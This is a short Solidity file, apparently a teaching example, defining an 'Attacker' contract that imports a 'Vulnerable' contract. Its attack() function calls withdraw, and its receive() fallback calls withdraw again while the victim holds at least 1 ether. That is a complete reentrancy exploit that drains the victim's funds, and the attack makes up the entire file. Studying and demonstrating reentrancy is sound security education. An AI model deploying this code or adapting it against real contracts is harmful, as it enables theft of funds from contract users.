import "./Vulnerable.sol";
contract Attacker {
 Vulnerable public victim;
 constructor(address _victim) {
 victim = Vulnerable(_victim);
 }
 function attack() external {
 victim.withdraw(1 ether);
 }
 receive() external payable {
 if (address(victim).balance >= 1 ether) {
 victim.withdraw(1 ether); // rappel !
 }
 }
}